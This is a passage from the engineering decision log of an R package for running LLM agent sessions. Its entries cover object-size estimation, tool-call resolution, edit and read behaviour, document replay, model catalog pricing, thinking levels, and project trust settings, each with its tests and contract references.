  holds a sourced file's lines and parse data; calls and formulas count `object.size()`), top-level
  environments, the home, the frames of running calls and their enclosures, and the environments of
  an S7 class copy (`duplicate()` never copies one). S7 stores a deep duplicate of its class in
  every object (`sys.function()`), so each copy counts; the first copy of a class is walked, later
  ones count as much. With `shared` (the current value) an image counts only the parts and strings
  the current value does not reach. A list or environment of more than 64 items walks its first and
  last items, then the others until they cost 10,000 parts and it has 8 samples (not the item that
  spent the budget); the rest count as the samples' mean bytes plus their distinct strings over
  their number; when walking `shared`, the unwalked items are marked seen. Past 100 levels or
  100,000 parts a part counts `object.size()`, an environment too, so a chain of thousands of
  environments cannot overflow the node stack. Replaces D-189's NA sizes (environments, functions,
  external pointers, compact sequences, S7 objects) and the median rank of unsized values, and the
  depth-4 `object.size()` checkpoint walk. NA remains only for promises, active bindings and missing
  arguments.
- Rule: `env_compact_seq()` (moved to `utils-size.R`) reads nine elements and confirms with
  `serialize()` (only an unexpanded compact sequence writes its state): `x = 1:1e6; x[5e5] = 0L` was
  a "(sequence)" with a wrong minimum. The workspace shape drops "(sequence)" and the
  `gptr_describe()` header "(compact sequence)"; the size (133 B) says it, and the header's check
  serialized a sequence-like vector a second time.
- Rule: a bound value is deep-copied when its size is below `gptr.value_copy_max` and its
  `object.size()` (what `duplicate()` can allocate: every list path, compact sequences written out)
  below `gptr.values_max_bytes`; the copy is kept when it is a new object holding below
  `gptr.value_copy_max` of its own (`env_snap_size(copy, home,
  value)`), else the value is held by name. So an environment, R6 object or external pointer is held
  by name (formerly "copy", though `duplicate()` returned it as is and the harness found it changed
  after an edit), as are `seq_len(2e6)` (a copy writes 7.6 MB) and `rep(list(x), 3)`, and
  `rep(list(x), 1e3)` is never duplicated. The fix branch's rule that a value of unknown size is
  copied and counts 0 bytes, and its long-sequence exception, are gone; `gptr.value` entries always
  carry `bytes`.
- Rule: `gptr.value_copy_max` defaults to 2 MiB (2097152; was 1 MiB). A themed plot with labels,
  facets or closure scales is 1.00 to 1.02 MB, about 50 KB of it ggplot2's ggproto objects, and its
  copy 914 to 922 KB, so it is copied like other plots.
- Rule: snapshot sizes are reused only while the fingerprint holds too, so a list edited in place is
  re-sized. `describe_binding()` describes with its home on the call stack, so its sizes leave the
  home out as the snapshot's do (holding the home in package state instead pinned the object:
  tracemem).
- Measured (R 4.6.1, ggplot2 4.0.3, S7 0.2.2; fidelity harness, 37 cases at the console and through
  `peter()`; truth: `lobstr::obj_size()` and the bytes not shared with namespaces; the value mode
  judged at the build's `gptr.value_copy_max`): defect rows 134 on main, 15 on this branch at the 2
  MiB default: 5 are lobstr's own undercount of an ALTREP wrapper's attributes
  (`vcfR::extract.gt()`; `object.size()` agrees with this rule), 3 srcref rows and 5 "serializes
  differently" rows unrelated to sizes (held deep copies `identical()` to the value: a tibble, two
  Seurat objects, and `df_big` and a data frame of plots, whose compact `id` column the copy writes
  out), and 2 environments held by name (this rule). The two themed plots just over 1 MiB (1.02 and
  1.00 MB), held by name at 1 MiB, are copied (922 and 914 KB) and survive the edit. A themed plot
  is 998 KB (unshared 928 KB; `object.size()` 15.8 MB) and is copied; seven themed plots 6.2 MB (6.1
  MB; 111 MB), so their edit is undoable again and their overwrite level 2, not 3; every checkpoint
  image within 1 KB of the truth but a formula's (896 B against 280 B) and a patchwork's (2.5 KB
  against 0 B); pinfsc50's `@fix` edit 1.3 MB (was 8.7 MB). The judges' stress objects (lists of 7
  to 200 plots, plots made in a function whose frame holds 3e4 records, records, JSON, `strsplit()`,
  `split()`, 2,000 model fits, `rep(list(x), 6e4)`, a long list ending in a 76 MB vector, an
  environment of 1e5 bindings, a 3,000-deep list) size within 0.6x to 1.2x of `lobstr::obj_size()`
  (`object.size()`: up to 8,000x) in at most 0.3 s, their checkpoint images within 1.3x in at most
  0.6 s; a deferred string vector (`as.character(1:1e6)`, an lm's names) is materialised by sizing,
  as by `object.size()`, and then counted in full.
- Measured per call: a themed plot 25 ms, seven 28 ms, pinfsc50 17 ms, the pbmc_small pipeline 2 ms,
  a 1e6-row data frame 5 ms, a 1e7 double 0 ms, a 1e5-element list 38 to 46 ms (its checkpoint form
  320 ms), a 1e6-element named vector 0.2 s (`object.size()` reads its names twice); a workspace of
  these six: first snapshot 107 ms, later ones 7 ms.
- Left as is: sizes are per object (strings and environments two bindings share count in both);
  package objects a user object reaches directly count (ggproto objects: about 50 KB a plot); code
  is not counted; memory behind external pointers is not seen; a deferred string vector is
  materialised when sized, as by `object.size()`; past the budget a list's tail is an estimate, and
  past 100 levels an environment counts 56 bytes; a bare `gptr_describe(x)` outside a run counts a
  non-global home its closures reach; an environment changed in place keeps its size until its shape
  changes; a held copy can exceed the value's size where `duplicate()` writes out a compact sequence
  (`df_big`: 1.9 MB held for 1.5 MB), up to `gptr.value_copy_max`.
- Contract-visible: 03 sections 3.2 (`utils-size.R`), 5.1 value policy (2 MiB), 6.4 R4, 7.5; 04
  sections 3.1 `gptr.value_copy_max` (`2097152`), 6.6 `gptr_return()` and `gptr_risk()`, 7.8
  `dot_facts()`, 7.9 `env_snapshot()` and `workspace_lines()`; `?gptr_options`, `?gptr_risk`,
  `?gptr_artifacts`, `?gptr_rewind`.
- Tests: env-snapshot, env-describe, ckpt-objects, ckpt-rewind, perm-classify, gptr-capture,
  session-object (a ggplot2 guard), utils-options, subagent-team, copy-eval, arch-layers. Evidence:
  progress/fixes.md Task FIX-13.

## D-248 - FIX-15 Cheat-sheet review: tools (2026-10-22)
- Rule: a direct tool call resolves only when its name is among the tools the session offered the
  model: the frozen array plus the `tool_add` declarations of every `tool_change` operator message
  on the active path and in the queue (`prompt_tools_known()`), taken once per batch by
  `run_tools()` and passed to `call_record(run, block, offered)`. Any other name (a registered tool
  removed with `-name`, left out by a preset, disabled through `tools.disable`, deferred or not
  `available()`) gets `Tool <name> not found` before hooks and the permission check, so an
  undeclared `ask` no longer stops a non-interactive auto run. `dispatch_nested()` still resolves
  `peter$` members in the registry under every preset; the MCP door already served declared tools.
  A direct call of an undeclared bridge (`sh`, `script`, `bg`, `jobs`, `py`, `sql`, `knit`) now
  reads `Tool <name> not found` before any hook; the S-4 hook text is reached only when a session
  declares the bridge by value (`tools = "+sh"`).
- Rule: with `gptr.noninteractive_ask = "deny"` a non-interactive mode block ends with the deny
  suffix in every mode, manual included (`context_mode_body()` tests deny first): a manual run's
  `ask` call is denied and the run goes on, so "questions asked with the ask tool, stop the run"
  was false.
- Rule: edit errors number edits from 1 (`edits[1]` is the first), as R and the schema gate do,
  at the console, inside `r` and from the direct tool; Pi's wording counts from 0. Applies to the
  not-found, empty-oldText, occurrences, overlap and must-be-a-string messages.
- Rule: `edit_normalize_args()` reads a named list of non-lists as one edit and refuses an edit
  without `oldText`/`old_text` or `newText`/`new_text`, naming both sets of fields ("edits[1] has
  no oldText or newText (it has: old, new)"). P10 read a missing field as "", so at the console
  `list(old =, new =)` said "oldText must not be empty" and an edit without newText deleted text.
- Rule: `peter$help()` lists a member's schema arguments when they are among its formals (was:
  equal to them), with an array's item fields, so `edit` and `find` now show theirs.
- Rule: a fuzzy edit changes only its matched span. `edit_splice_fuzzy()` maps each span boundary
  back to the original bytes (`fuzzy_offsets()`: the per-character normalisation aligned with the
  line's own from both ends) and splices newText there, so the rest of a touched line keeps its
  bytes (curly quotes, ligatures, U+00B5, special spaces, trailing spaces after the match, a
  combining accent). Pi rewrites the touched lines from the fuzzy view; that stays as the fallback
  when a boundary cannot be mapped (it lies between two combining accents on its line, or inside a
  ligature), and then the reasons add "the touched lines were rewritten in normalised form". A
  `gptr_patch` keeps the reasons (`reasons`, chr) and prints them bracketed between the message and
  the diff when fuzzy, as the model reads them.
- Rule: the `<r_session>` `out` fragment says "Use peter$out(), peter$help(), peter$search() and
  peter$plot() only with record = false." only when a document is bound (`ctx$input$document`),
  the freeze input that gives `r` its `record` argument; without one, `record` read as an argument
  of those helpers (`peter$help("edit", record = FALSE)`: unused argument).
- Rule: `read` and `peter$read()` count lines as `readLines()` does: a final newline ends the last
  line (in-memory, UTF-16/32 and sparse-index paths), so a 3-line file written by `writeLines()`
  has total 3, not Pi's 4 (`split("\n")`), and the notices, `lines_total`, the `total` attribute
  and the window lose the phantom empty line; an empty file stays empty and "\n" alone is one
  empty line. The read text of such a file no longer ends in "\n".
- Rule: `peter$py()` refuses `RETICULATE_PYTHON=managed` (reticulate's request for a uv-managed
  download) as it refuses an unconfigured Python, before `reticulate::import_main()`; P22's guard
  let any non-empty value through. Both refusals now advise `reticulate::use_python("<path>")`
  then `reticulate::py_config()`, not "activate a virtual environment", which in R reads as
  `reticulate::use_virtualenv()`, a choice the guard does not see.
- Contract-visible: 04 sections 4.4 call record (`tool` NULL when not offered), 7.6
  `dispatch_tools()`, 9.3 suffix order, 5.10 `gptr_patch` (`reasons`, print), 7.10 `edit_file()`
  (fuzzy splice), IC-48 (`record = false` sentence), 7.10 `read_file()` (line count); 03 section 7.3
  (`out` without a document); P22 Task 5 S-4 refusal (an undeclared bridge is not found first), P22
  Task 7 provisioning guard (`managed`).
- Tests: test-agent-dispatch.R "a direct call to a tool the session did not offer ...", "an ask the
  non-interactive auto preset did not offer ...", "a tool added to a continued session ..." and the
  frozen-schema block;
  test-bridge-lang.R, test-bridge-sh.R through-run refusals; test-prompt-context.R mode suffixes;
  test-tool-edit.R "edit errors number edits from 1", "an edit without oldText or newText";
  test-tool-namespace.R `peter$help("edit")`; test-tool-edit.R "a fuzzy match changes only its
  span" and "gptr_patch prints the message"; test-tool-namespace.R "the out fragment names record =
  false only when the r tool takes it"; test-tool-read.R "a final newline ends the last line";
  test-bridge-lang.R "peter$py() refuses RETICULATE_PYTHON=managed".
  Evidence: progress/fixes.md Task FIX-15 tools-1, tools-5, tools-6, tools-7, tools-8, tools-9,
  tools-10, tools-12.

## D-249 - P15 Cheat-sheet review of history documents (2026-10-22)
- Rule: a document's deferred or pending sidecar is kept in the `.gptr/` of its project, else in
  `R_user_dir("gptr", "cache")/pending/` (was `tempdir()/gptr`, which no other process sees and R
  deletes at exit: a closed kernel's and a killed Rscript run's blocks were lost without a word).
  Same name, mode and checks; `gptr_cache()` prune and clear never touch it (IC-51). The document's
  lock is `locks/<sha1>` in that `.gptr/` or `pending/` (was this process's workspace root,
  `tempdir()/gptr` outside a `.gptr/`, so two runs of one document shared its sidecar but not its
  lock), and `gptr_cache("info")` lists `pending/` in a second `sidecar` row.
- Rule: `gptr_doc(path, sync = TRUE)` informs a `notice`, "Wrote N block(s) into <doc>." or "No
  pending blocks for <doc>.", and leaves a dead run's recovery to the sync, so the count includes
  it.
- Rule: a `gptr_doc()` binding is consent for its own document only; a call located in another
  document (a sourced or `Rscript` script) records there or nowhere. When that document's consent
  cannot be given, a call that could record (record not FALSE, not replay mode) informs a `notice`
  once per document: "gptr did not record this call: it is in <doc>, but gptr_doc() bound <bound>.
  ..." (was silent); without a binding it stays silent (IC-45).
- Rule: a transcript's `# machine log:` names the session log only outside `tempdir()/gptr`, which R
  deletes at exit; else, or without a log, it reads
  `none kept (gptr_init() keeps session logs in .gptr/)` (was the dead absolute path, or `(none)`).
- Rule: the `r` tool's `details$outputs` holds one `list(lines, n)` per recorded expression, its
  first lines (the option, else the setting `doc$output_lines`) and their count (was one flat vector
  cut per expression without a mark); the block cuts once and `#> ... (N more lines)` counts every
  line not shown, so a dropped expression's output is dropped with it. A flat vector of an older
  session still renders.
- Rule: a block header writes `cost=` whenever the turn's cost is known, `cost=0` for a free route
  (was only above 0), so `gptr_blocks()` lists `0` there and `NA` only when the cost is unknown or
  not recorded (IC-74).
- Rule: a replay adds no turn to a session whose active path holds the block's `gptr.doc_block`
  entry, not undone (the session that recorded it, replayed in the same process: was one more turn
  per block, so later turns, `turn=` and `gptr_fork(at =)` were off); it still records
  `gptr.replay`, `seen` and the `value=` name, unless the session holds a value of that turn:
  replayed into another environment of the recording process, it keeps the recorded value (was a
  name bound only there: `$value` NULL, "`.gptr_value_<id>` ... is not bound") (IC-46).
- Rule: a top-level `gptr_return(<expression>)` (one argument, unnamed or `x`, not a bare name;
  called or piped, on any number of lines) is recorded as `.gptr_value_<block id> = (<expression>)`
  with `value=.gptr_value_<block id>` when no other `gptr_return()` can run after it (one in a later
  expression or in a function can), so every replay and a plain export recompute it (was
  `value=<its label>` and the line dropped: replay said "not bound" and `$value` was NULL);
  `gptr_return(<name>)` is unchanged; `value=` holds one name, never an expression's label, else is
  omitted (11.5). Such a call inside another expression is kept and records no value; replaying its
  block into a session that holds no value of its turn (the recording one holds it) informs a
  `notice` once per block and process, "No recorded value for block <id> of <doc>: ..." (IC-46,
  IC-48). R served over MCP to a CLI route records the designated name in its `gptr.mcp_r` entry
  (`value`), as the `r` tool's `details$value`, so the same holds there.
- Rule: a team or fan-out block records the code of each child that designated a value with
  `gptr_return()` in its child overlay, as for a child with exports (was only with exports), and
  `children=` entries are `<name>:<session id>[:<value>]`, the third field the child's `value=` name
  (a bare name or `.gptr_value_<block id>`); replay designates it and the fan-out route binds each
  replayed child's element as `.x` in its home, so `f$value` and `tm$x$value` replay in any process
  (were NULL outside the recording one, without a word). An entry of two fields, as written before,
  replays as before; a child name holding `:` or `,` still has no replayable entry (IC-47).
- Rule: a session rebuilt from its JSONL for a replay keeps no value record of a turn after the
  recorded one (a replay in the recording process advanced a team child and stored a value record
  without its copy, which hid the child's value in every later process; IC-46).
- Rule: a replayed session's footer reads `replayed` in place of its status until a request adds
  usage, and `unknown tokens . unknown cost` while it holds no stored request, as a reconstruction
  from the document (was the recorded run's footer, byte-identical to a live one, or a known zero
  `0 tokens . $0.0000`; IC-74).
- Rule: `gptr_export()` turns a top-level `gptr_doc()` whose string literal names the source into a
  comment (raw R) or rebinds it to the destination (Peter format; alone on its lines, else refused);
  other `gptr_doc()` calls are kept (was kept verbatim: the Peter script's calls recorded nowhere
  under `Rscript`, console turns went into the source). A raw export refuses a session handle only
  when read after its `peter()` statement and before ordinary code assigns the name (was any other
  statement naming it), and a function naming any handle of the document wherever it is defined, as
  it reads the name when called.
- Rule: outside a `.gptr/` workspace the session store and the S2 cache are in `tempdir()` and end
  with R, by design. A `gptr_resume()` store miss there adds "Without a .gptr/ workspace, sessions
  last until R exits; gptr_init(\".\") keeps them."; a replayed session or team child whose `$text`
  stays `NA` informs one `notice` per document and process, "No recorded answer for <doc>: replayed
  answers ($text) are NA." (plus the `gptr_init()` hint outside a workspace). Both were silent
  (IC-46).
- Rule: `gptr_return()`'s once-per-session notice outside a run is silent in replay mode
  (`replay = "replay"`, `GPTR_REPLAY=replay`), as P08 implements IC-48; a document sourced under
  `"auto"` gets it (the text said "silent while a document is replayed").
- Steering review: a `## Steer:` or `## Follow-up:` line is steering with or without the space after
  the colon, and a blank text is written without it (was `## Steer: `, which an editor's trim made a
  user-edited block that `gptr_export()` refused); the block id fills only gptr's own lines, the
  hidden value name and the overlay and team homes (was every body line, so a steer or model code
  holding the placeholder was recorded with the id; IC-49). The text of a steer, follow-up, decision
  or agent line stays one line (U+0085, U+2028 and U+2029 also become spaces) and its control, bidi
  and zero-width characters are written `<U+XXXX>` (`ui_escape()`, rule C1; were written raw, so
  `source(echo = TRUE)` drew escape sequences; 11.5 body). A console transcript records a run of any
  settled status, one that did not end `idle` with a last `## Run: <status>` line and no cached
  answer (was only `idle` runs, P15 decision 5, so an aborted or failed run vanished with its code
  and steers and the next turn began a new session; IC-49). A replay reconstructs a block's steers
  and follow-ups in body order, between its runs of code (a steer as the live relay); a
  reconstructed piped session gains each block's turn, and one rebuilt from its JSONL moves to the
  end of each block's turn, at the block's `gptr.doc_block` entry, until a live run (was one merged
  `r` call and no steer, and every piped turn after the first lost, a dead branch in the session
  file, also in every process after a replay that stopped at an earlier block; IC-46). Each replay
  of a block, also a second source in one process, sets its steer and follow-up texts on the session
  as its notes: `gptr_steer()` or a pipe into the idle replayed session drops an equal text with one
  notice, and a matching item already queued is taken back (was sent again: replay mode failed for
  want of a record, auto mode made an extra model call and recorded the steer twice, and a second
  source in one process found no notes); a live run clears them. A turn `gptr_step()` or
  `gptr_wait()` starts from queued input under a binding says once that it is not recorded (IC-55).
- Contract-visible: 04 sections 4.4 `r` details `outputs` and `value`, 5.1 `print` and `.d`
  `replay_rows`, 6.4 `gptr_doc()` and `gptr_cache()`, 6.5 `gptr_resume()` and `gptr_steer()`, 6.6
  `gptr_return()`, 7.6 replay functions, 7.15 `doc_block_lines()`, 11.5 `cost`, `value`, `children`,
  body and transcript, 11.9, 15.3 IC-45, IC-46, IC-47, IC-48, IC-49, IC-51, IC-55; 03 sections 4.3,
  5.1, 6.9.1, 6.9.3; `?gptr_doc`, `?gptr_cache`, `?gptr_blocks`, `?gptr_return`,
  `?print.gptr_session`, `?gptr_export`, `?gptr_steer`; vignettes script-as-history,
  teams-and-background.
- Tests: test-doc-io: the user-cache sidecar, its lock and listing, the cross-process kernel and
  killed-run sync, the live-run sync; test-doc-replay: the other-binding notice and its four silent
  cases; test-doc-formats: the machine-log line with and without `.gptr/`; test-doc-blocks: recorded
  `#>` cuts, the known-zero cost; test-tool-r: per-expression outputs; test-doc-replay: the listed
  zero cost, the in-process replay, one into another environment; test-session-object: a held or
  undone block; test-doc-blocks, test-doc-replay, test-doc-io, test-doc-export, test-mcp-recording:
  a recorded `gptr_return(<expression>)`; test-doc-blocks, test-doc-replay, test-doc-io: each
  `gptr_return()` shape replays its value or says once why not; test-doc-replay: fan-out and team
  children's values in the recording process, an in-process replay and two simulated later
  processes, a three-field `children=` entry; test-session-object: the replayed footer;
  test-doc-export: the source's `gptr_doc()` line, an exported Peter script recording into itself,
  handle position, a function naming a handle; test-session-store: the resume hint; test-doc-replay:
  the no-answer notice in process, under `Rscript` and for fan-out children; test-doc-blocks: a
  blank and a trimmed steer line, the block id only in gptr's lines, escaped comment lines;
  test-doc-replay: an aborted or failed console run and its re-source, a steered chain's live
  context rebuilt and reconstructed, steers and follow-ups between runs, recorded steers not sent
  again; test-session-object: the seek along piped blocks; test-gptr-sdk: the unrecorded-turn
  notice. Evidence: progress/fixes.md Task FIX-16 doc-1, doc-2, doc-8, doc-10, doc-11, replay-1,
  replay-2, replay-2c to -2h, replay-3, replay-4b, replay-5, export-2, export-2b, store-1, doc-1b,
  steer-doc-1 to -5, steer-doc-4b, steer-doc-5b.

## D-250 - FIX-17 Cheat-sheet review: models (2026-10-22)
- Rule (catalog-1): `catalog_prices_from()` turns each models.dev context tier into one `>Nk` row
  and reads the legacy `cost.context_over_200k` only when no context tier is given (models.dev now
  ships it as a copy of `tiers[[1]]`, 620 of 620 models); a repeated tier label is dropped. Formerly
  a 200k tier gave two `>200k` rows, which `prices_df()` rejects (31 refreshed models failed to
  resolve), and a 272k or 256k tier gained a `>200k` premium row (76 models). `prices_df()` stays
  strict for declared prices. `catalog_snapshot()` stamps `converter = 2L` (`catalog_converter`); a
  refreshed cache without it is ignored in favour of the snapshot and is refreshed without
  `If-None-Match`, because models.dev answers 304 and kept the old rows. The shipped snapshot is not
  checked; `schema_version` stays 1.
- Rule (catalog-2): `model_match()` ends at an alias name that has no model (target NA, or a
  provider that is not registered) after IC-19's provider step (a registered provider of that name
  runs its first declared model) and before the fuzzy step; `model_resolve()` raises `unknown_model`
  naming the alias, also with a thinking suffix. Formerly offline `"gemini"` (no Gemini Pro in the
  seed) ran google/gemini-3.8-flash by substring. The shipped orchestration skill uses `"flash"`.
- Rule (prompt-1): `model_output_cap(window, max_output)` = `min(max_output, window / 2)` when both
  are known (models.dev often gives the whole window as max_output); `compact_threshold()` reserves
  it, and `prompt_request_context()` and `request_fallback()` send it as `max_tokens`. Formerly
  max_output = context gave a threshold of -8,000 (40 refreshed models refused, e.g. MiniMax-M3,
  gpt-oss-120b) and `max_tokens` equal to the window. `prompt_floor_check()` names `compact_at`
  (`arg = "compact_at"`) when the window is unknown or the threshold equals the cap alone, and both
  refusals hint `tools = "minimal"`, not `preset =` or `context =
  "names"`; formerly a 1,050,000-token model was "too small" for `compact_at = 5000`.
- Rule (ollama-2): `run_target()` and `run_route()` take a live request's model from
  `run_model_ready()`, which prepares a selected Ollama route (`model_prepare()` with the run's
  safety record) unless a provider registered for the session only names it, after `replay_guard()`
  (a router's fallback default had no earlier guard). Formerly System 2 never prepared, so evidence,
  held in memory only, needed `gptr_models(refresh = TRUE)` in every R session, and a saved default
  Ollama model failed in each new one.
- Rule (catalog-3): `model_resolve()`'s unknown-model error for `<pid>/<id>`, where `<pid>` is a
  models.dev route (`catalog_modelsdev_ids()`) with no catalog row, adds "The catalog lists no <pid>
  models yet; gptr_models(refresh = TRUE) downloads them from models.dev." Formerly the seed-only
  snapshot (no openrouter, groq, deepseek, mistral, together, xai, cerebras, fireworks, azure or
  bedrock rows) gave a bare "Unknown model reference". A route with rows, or a provider the user
  registered, keeps the plain message.
- Rule (provider-2): a model record's `prices` (in `gptr_provider(models =)` and
  `gptr_spec("model")`) is a data frame or a list of price records; `spec_model_metadata()`
  normalises it with `prices_df()` through the new `prices.table` service (P05; L0 may not call L1,
  IC-09, IC-33) and re-raises a bad table as `invalid_spec` naming `<prefix>prices`. Formerly only a
  data frame passed (the list form works in `gptr_config(providers =)`), and a string price or
  duplicate tiers passed registration and failed at the first call without context.
- Rule (config-2): `gptr_config()` keeps a project write and then, when the project is not trusted
  (a recorded "no" included), warns `untrusted_setting` (once per root and keys) naming each key
  whose untrusted contribution (`settings_project_value()`) is not what trust would apply, with
  `gptr_trust("<root>", trust = TRUE)` and `.scope = "session"` as the ways out. Tightening
  (`mode = plan`, deny and ask rules) stays silent; a `permissions` write with allow rules is named
  `permissions.allow`, the one list an untrusted project drops. Formerly the value was saved without
  a word and, for a recorded "no", nothing ever mentioned trust.
- Rule (config-3): after any write, `gptr_config()` checks `model`, `small_model` and `system1`
  (less `emulate:`; a router name or `router:` passes) with `model_canonical(strict = TRUE)` and on
  `unknown_model` warns `unknown_model_setting` with that message and the undo call; the value is
  kept (a later `gptr_register()` or refresh can make it valid, section 6.1.3). Another `gptr_error`
  (an invalid declared price table) is left to the call that uses the model: the check never fails a
  saved write. Formerly a typo such as `model = opuss` saved at user scope was silent and failed
  every later bare `peter()`, while the console's `/model` checks at once.
- Rule (config-4): `inst/templates/settings.json`, which `gptr_init()` writes, is `{"version": 1}`.
  It held `"mode": "manual"` and `"record": "ask"` (the defaults), which as a project layer beat a
  user-level `mode = auto` or `record = "auto"` in every initialised project, since a tighten key
  applies from any project. A trusted project's `mode` now applies as written unless it is `yolo`
  (`settings_project_value()`); an untrusted project still only tightens it, and
  `gptr_config(mode = yolo)` at project scope is `invalid_argument` naming `.scope = "user"` and
  `"session"`. Formerly a trusted project's `mode = auto`, which `gptr_config(mode = auto)` writes
  at the default project scope, and a project `yolo` were saved and silently ignored. The plan freed
  every tighten key of a trusted project; `context`, `record` and plugin tighten settings still only
  tighten, because a project `record = "auto"` would be write consent, which IC-45 (req-7) reserves
  to the person, and `context` bounds what reaches providers. Projects made earlier keep their file;
  NEWS says to delete the two keys.
- Rule (thinking-1): `bedrock_build()` sends a Claude model (id containing `anthropic.claude`) whose
  record declares `capabilities$adaptive_thinking` the adaptive fields of `anthropic_thinking()` in
  `additionalModelRequestFields` (`thinking`, `output_config.effort`); every other model, an
  undeclared Claude record included, gets no thinking field and, for a level other than `off`, a
  `notice` once per model naming `capabilities = list(adaptive_thinking = TRUE, effort = TRUE)`. Why
  no budget and no id inference: a record cannot say it thinks on a budget (`model_capabilities()`
  fills undeclared flags with `FALSE`), Opus 4.8 refuses `enabled` with HTTP 400 and Claude 4.5 and
  earlier have no adaptive mode, so any guess fails a call for asking more reasoning, while sending
  nothing answers as before; an id rule would also go stale with each release. Formerly every level,
  `:max` and `off` sent the same body (D-193 cut thinking out); the first round sent an undeclared
  record a budget, which broke `versa-bedrock/us.anthropic.claude-opus-4-8` at `high`. Measured on
  the Versa gateway: Opus 4.8 declared adaptive returns signed thinking; undeclared at `high`
  answers without thinking.
- Rule (thinking-3): `check_choice()` and `gateway_choice()` report a string that is not a choice
  through `choice_abort()`: "`<arg>` must be one of ...; the string given is not one of them.", plus
  "Did you mean "<choice>"?" for a choice equal to it but for case. The value is never quoted; a
  non-string keeps `arg_abort()`'s class and length. Formerly `thinking = "ultra"` read "not a
  character of length 1".
- Rule (thinking-4): `model_clamp_thinking(levels, level, ref = NULL)` still gives the nearest level
  the model has (upwards first, IC-74); given `ref` and a changed level it informs
  `thinking_clamped` once per model and level. `run_target()`, `run_model_resolve()`,
  `route_answer()` and `model_resolve()` pass the model's ref; `prompt_request_context()`'s estimate
  does not. Formerly `opus:off` ran at `low` and `thinking = "max"` on a reasoning record without
  `thinking_levels` (off..high, now documented in `?gptr_provider`) ran at `high` without a word.
- Rule (capture-1): `ident_shadow_notice()` also informs `alias_shadowed` when the shadowed variable
  holds a spec the argument accepts (`ident_spec_ok()`) whose `name` is not the identifier; the
  identifier still wins and a function stays silent (packages export `claude`, `plan`, `write`).
  Formerly `opus =
  gptr_fake_provider(...)` then `model = opus` ran the alias's model without a word. The plan named
  every accepted spec; comparing `name` keeps a provider registered under its variable's name
  silent, as an equal character value is.
- Rule (s1-1): `route_refuse_s1_args()` (was `route_refuse_s1_images()`, whose refusal still comes
  first) runs in the `nested`, `continue` and `new` routes, and through `subagent_route_checks()` in
  the `team` and `fanout` routes (P19, L4; a contract edge of the layering test); it refuses the
  first of `choices`, `levels`, a `threshold` other than 0.5, `min_confidence` and `uncertain` as
  `invalid_argument` naming it, before any request, and points to a decision model (`model = jev`,
  which runs through a chat model after `gptr_config(system1 = "emulate:<ref>")`; the setting alone
  moves no call to emulation). An explicit `threshold = 0.5` passes (no `missing()` tracking); a
  call that names no model is "this call". The `classifier` route (order 10, before `team` and
  `fanout`) refuses `agents =`, then `parallel =`, as `invalid_argument` naming it, since a decision
  model answers in one call. Formerly they were validated and dropped: a chat model returned a
  session, on which `sum()`, `[` and `gptr_prob()` failed, `parallel = 2,
  choices =` ran two sub-agents, and a decision model ignored `agents =` and `parallel =`.
- Rule (s1-2): `s1_abstain()`'s `uncertain = "stop"` condition adds `index`, `names` (`NULL` for
  unnamed input), `confidence` (what the band tests: `abs(2 * p - 1)` for decisions, the stored
  confidence otherwise) and `value` (every answer, since the abort runs before `s1_record()`);
  `prob` and `min_confidence` stay. The message lists the first ten names, or positions where a name
  is empty, and says that `$value` holds every answer and `uncertain = NA` keeps the others.
  Formerly it carried only `prob` (P(yes) or the chosen option's probability) and no way to tell
  which inputs were uncertain.
- Rule (s1-4): the factor that `s1_run()` returns for factor `choices` or `.opts$output = "factor"`
  (P13, INFRA-18) carries `attr(, "meta") = list(errors = <df>)` when elements failed; otherwise it
  has only names and levels. Formerly every attribute was dropped after `s1_failures()` had warned
  "see attr(x, "meta")$errors". The plan kept the whole `meta`, but `print.factor()` prints every
  attribute other than levels and class (R 4.6): a two-element factor with `s1_meta()`'s fields
  printed 63 lines instead of 3 (measured), on every call. Probabilities stay off, as planned:
  `[<-.factor` keeps attributes, so they would go stale.
- Contract-visible: 04 sections 11.9 (model catalog key), 11.10 (`converter` and the conversion
  rule; an alias with no model); 03 section 6.11 and 04 sections 7.7 (threshold formula), 8.1
  (`params$max_tokens`), 15 IC-71 (the refusal); 07 section 2.1 and the 04 `model_prepare()` row
  (P06 prepares); the 04 `model_resolve()` row (the empty-route hint); 04 sections 7.0
  (`prices.table`) and 10.2 rows 1 and 3 (`prices`), `?gptr_provider`; 04 `gptr_config()` and
  section 2.2 warnings (`untrusted_setting`, `unknown_model_setting`); 04 `gptr_config()` project
  scope, sections 10.2 row 24, 11.2 text and `mode` row, 11.16, 15 IC-53 item 1 and IC-78, 03
  sections 5.9, 6.8.1 and 6.8.2, `?gptr_config` and the configuration vignette (a trusted project's
  `mode`; the template); 04 section 15 IC-80 (thinking) and `?gptr_provider`'s bedrock-converse
  example (`reasoning`, `capabilities`); 04 section 1.1 (a string that is not a choice); 04
  sections 2.2 messages (`thinking_clamped`), 4.9 `thinking` row, 03 section 8.4 model references
  and `?gptr_provider` (`thinking_levels`); 03 section 4.1.3 and 04 section 6.1.3 (`alias_shadowed`
  for a spec); 03 section 4.1, 04 section 6.1.1 step 5 and `?peter` (System 1 arguments on a
  conversational route; `agents` and `parallel` on a decision model); 04 section 2.2 `s1_uncertain`
  row (its fields); 03 section 4.1.5, `?peter`, `?gptr_prob` and the system-one vignette (the factor
  result).
- Tests: test-catalog-models.R "each models.dev price tier is read once; ...", "a cache converted by
  an older gptr is ignored and downloaded again in full", "an alias with no model in the catalog is
  unknown, not a fuzzy match"; test-prompt-compact.R "the output reserve is at most half the window
  (D-250)"; test-prompt-sections.R "the floor check blames compact_at when it sets the threshold
  (D-250)", "a model whose max_output is its whole window runs and asks for half of it (D-250)";
  test-catalog-models.R "a System 2 call prepares its selected Ollama model as System 1 does", "an
  unknown id on a route with no catalog models says a refresh fills it (D-250)"; test-ext-specs.R
  "model prices are a data frame or a list of price records, checked at registration";
  test-aaa-state.R (40 services); test-gptr-config.R "gptr_config() warns when an untrusted project
  will not apply what it saved (D-250)", "gptr_config() warns when a saved model setting names no
  known model (D-250)", "a trusted project sets mode; context, record and untrusted modes only
  tighten (D-250)", "gptr_config(mode = ) in a trusted project applies there; yolo is refused
  (D-250)", "a gptr_init() project leaves mode and record to the user's settings (D-250)";
  test-provider-bedrock.R "a Claude model declared adaptive gets the thinking level; others get none
  (D-250)"; test-live-bedrock.R (opt-in) "thinking = 'high' on an adaptive Claude model is signed",
  "a Claude record not declared adaptive answers at 'high'"; test-utils-conditions.R "a string that
  is not one of the choices is reported as such, never quoted (D-250)"; test-agent-run.R "a thinking
  level the model lacks is announced once per model and level (D-250)"; test-catalog-models.R "a
